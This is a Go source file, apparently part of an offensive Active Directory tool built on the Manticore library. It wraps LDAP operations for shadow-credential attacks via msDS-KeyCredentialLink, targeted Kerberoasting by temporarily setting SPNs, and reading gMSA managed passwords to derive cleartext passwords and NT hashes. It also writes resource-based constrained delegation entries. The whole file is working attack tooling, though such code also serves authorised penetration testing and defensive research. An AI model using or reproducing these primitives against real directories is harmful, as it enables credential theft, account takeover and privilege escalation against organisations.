package directory

import (
	"encoding/hex"
	"fmt"
	"strings"

	manticoremd4 "github.com/TheManticoreProject/Manticore/crypto/md4"
	mldap "github.com/TheManticoreProject/Manticore/network/ldap"
	tattributes "github.com/TheManticoreProject/Manticore/windows/activedirectory/attributes"
)

// GetKeyCredentialLinks returns the raw msDS-KeyCredentialLink blobs for dn.
func (c *Client) GetKeyCredentialLinks(dn string) ([]string, error) {
	if c == nil || c.sess == nil {
		return nil, fmt.Errorf("directory: not connected")
	}
	vals, err := mldap.GetKeyCredentialLinks(c.sess, dn)
	if err != nil {
		return nil, fmt.Errorf("directory: read KeyCredentialLink: %w", err)
	}
	return vals, nil
}

// AddKeyCredentialLink appends one composed KeyCredentialLink value to dn.
func (c *Client) AddKeyCredentialLink(dn, value string) error {
	if c == nil || c.sess == nil {
		return fmt.Errorf("directory: not connected")
	}
	if strings.TrimSpace(dn) == "" || strings.TrimSpace(value) == "" {
		return fmt.Errorf("directory: target DN and KeyCredentialLink value are required")
	}
	if err := mldap.AddKeyCredentialLink(c.sess, dn, value); err != nil {
		return fmt.Errorf("directory: add KeyCredentialLink: %w", err)
	}
	return nil
}

// RemoveKeyCredentialLinks removes every KeyCredentialLink for which keep
// returns false (nil keep removes all).
func (c *Client) RemoveKeyCredentialLinks(dn string, keep func([]byte) bool) error {
	if c == nil || c.sess == nil {
		return fmt.Errorf("directory: not connected")
	}
	if keep == nil {
		keep = func([]byte) bool { return false }
	}
	if err := mldap.RemoveKeyCredentialLink(c.sess, dn, keep); err != nil {
		return fmt.Errorf("directory: remove KeyCredentialLink: %w", err)
	}
	return nil
}

// AddServicePrincipalName adds spn to the servicePrincipalName of dn.
func (c *Client) AddServicePrincipalName(dn, spn string) error {
	if c == nil || c.sess == nil {
		return fmt.Errorf("directory: not connected")
	}
	if err := c.sess.AddServicePrincipalName(dn, spn); err != nil {
		return fmt.Errorf("directory: add SPN: %w", err)
	}
	return nil
}

// RemoveServicePrincipalName removes spn from the servicePrincipalName of dn.
func (c *Client) RemoveServicePrincipalName(dn, spn string) error {
	if c == nil || c.sess == nil {
		return fmt.Errorf("directory: not connected")
	}
	if err := c.sess.RemoveServicePrincipalName(dn, spn); err != nil {
		return fmt.Errorf("directory: remove SPN: %w", err)
	}
	return nil
}

// TargetedKerberoast temporarily sets spn on dn, runs roast, and restores the
// account's prior servicePrincipalName state via Manticore's atomic helper. A
// pre-existing SPN is left untouched.
func (c *Client) TargetedKerberoast(dn, spn string, roast func() error) error {
	if c == nil || c.sess == nil {
		return fmt.Errorf("directory: not connected")
	}
	if err := c.sess.TargetedKerberoast(dn, spn, roast); err != nil {
		return fmt.Errorf("directory: targeted kerberoast: %w", err)
	}
	return nil
}

// GMSAPasswordInfo is the derived gMSA credential plus safe metadata from the
// MSDS-MANAGEDPASSWORD_BLOB. Previous password bytes are never returned; only
// their presence is exposed.
type GMSAPasswordInfo struct {
	Password                       string
	NTHashHex                      string
	HasPreviousPassword            bool
	QueryPasswordIntervalTicks     int64
	UnchangedPasswordIntervalTicks int64
}

// ParseGMSAPasswordInfo decodes an MSDS-MANAGEDPASSWORD_BLOB, derives the gMSA
// NT hash (MD4 of the UTF-16LE managed password bytes), and surfaces previous
// password presence and password-interval metadata.
func ParseGMSAPasswordInfo(raw []byte) (GMSAPasswordInfo, error) {
	blob, err := tattributes.ParseManagedPasswordBlob(raw)
	if err != nil {
		return GMSAPasswordInfo{}, fmt.Errorf("directory: parse msDS-ManagedPassword: %w", err)
	}
	sum := manticoremd4.Sum(blob.CurrentPasswordBytes)
	return GMSAPasswordInfo{
		Password:                       blob.CurrentPassword,
		NTHashHex:                      hex.EncodeToString(sum[:]),
		HasPreviousPassword:            len(blob.PreviousPasswordBytes) > 0,
		QueryPasswordIntervalTicks:     blob.QueryPasswordIntervalTicks,
		UnchangedPasswordIntervalTicks: blob.UnchangedPasswordIntervalTicks,
	}, nil
}

// ParseGMSAPasswordBlob decodes an MSDS-MANAGEDPASSWORD_BLOB and derives the
// gMSA NT hash (MD4 of the UTF-16LE managed password bytes).
func ParseGMSAPasswordBlob(raw []byte) (password string, ntHashHex string, err error) {
	info, err := ParseGMSAPasswordInfo(raw)
	if err != nil {
		return "", "", err
	}
	return info.Password, info.NTHashHex, nil
}

// ReadGMSAPasswordInfo queries msDS-ManagedPassword for the gMSA object at
// accountDN and returns the password, NT hash and safe metadata. The LDAP
// principal must have read access to the attribute.
func (c *Client) ReadGMSAPasswordInfo(accountDN string) (GMSAPasswordInfo, error) {
	if c == nil || c.sess == nil {
		return GMSAPasswordInfo{}, fmt.Errorf("directory: not connected")
	}
	entries, err := c.sess.QueryBaseObject(accountDN, "(objectClass=*)", []string{"msDS-ManagedPassword"})
	if err != nil {
		return GMSAPasswordInfo{}, fmt.Errorf("directory: query gMSA: %w", err)
	}
	if len(entries) == 0 {
		return GMSAPasswordInfo{}, fmt.Errorf("directory: object %q not found", accountDN)
	}
	vals := entries[0].GetRawAttributeValues("msDS-ManagedPassword")
	if len(vals) == 0 || len(vals[0]) == 0 {
		return GMSAPasswordInfo{}, fmt.Errorf("directory: msDS-ManagedPassword is empty or not readable for %q", accountDN)
	}
	return ParseGMSAPasswordInfo(vals[0])
}

// ReadGMSAPassword queries msDS-ManagedPassword for the gMSA object at
// accountDN and returns the cleartext password and derived NT hash. The LDAP
// principal must have read access to the attribute.
func (c *Client) ReadGMSAPassword(accountDN string) (password string, ntHashHex string, err error) {
	info, err := c.ReadGMSAPasswordInfo(accountDN)
	if err != nil {
		return "", "", err
	}
	return info.Password, info.NTHashHex, nil
}

// ReadRBCD returns the allowed SIDs configured in the RBCD descriptor of dn.
func (c *Client) ReadRBCD(dn string) ([]string, error) {
	if c == nil || c.sess == nil {
		return nil, fmt.Errorf("directory: not connected")
	}
	_, sids, err := c.sess.ReadRBCD(dn)
	if err != nil {
		return nil, fmt.Errorf("directory: read RBCD: %w", err)
	}
	return sids, nil
}

// WriteRBCD sets msDS-AllowedToActOnBehalfOfOtherIdentity on dn to allow sids.
func (c *Client) WriteRBCD(dn string, sids ...string) error {
	if c == nil || c.sess == nil {
		return fmt.Errorf("directory: not connected")
	}
	if strings.TrimSpace(dn) == "" {
		return fmt.Errorf("directory: target DN is required")
	}
	if len(sids) == 0 {
		return fmt.Errorf("directory: at least one allowed SID is required")
	}
	if err := c.sess.WriteRBCD(dn, sids...); err != nil {
		return fmt.Errorf("directory: write RBCD: %w", err)
	}
	return nil
}

// ClearRBCD removes msDS-AllowedToActOnBehalfOfOtherIdentity from dn.
func (c *Client) ClearRBCD(dn string) error {
	if c == nil || c.sess == nil {
		return fmt.Errorf("directory: not connected")
	}
	if err := c.sess.ClearRBCD(dn); err != nil {
		return fmt.Errorf("directory: clear RBCD: %w", err)
	}
	return nil
}
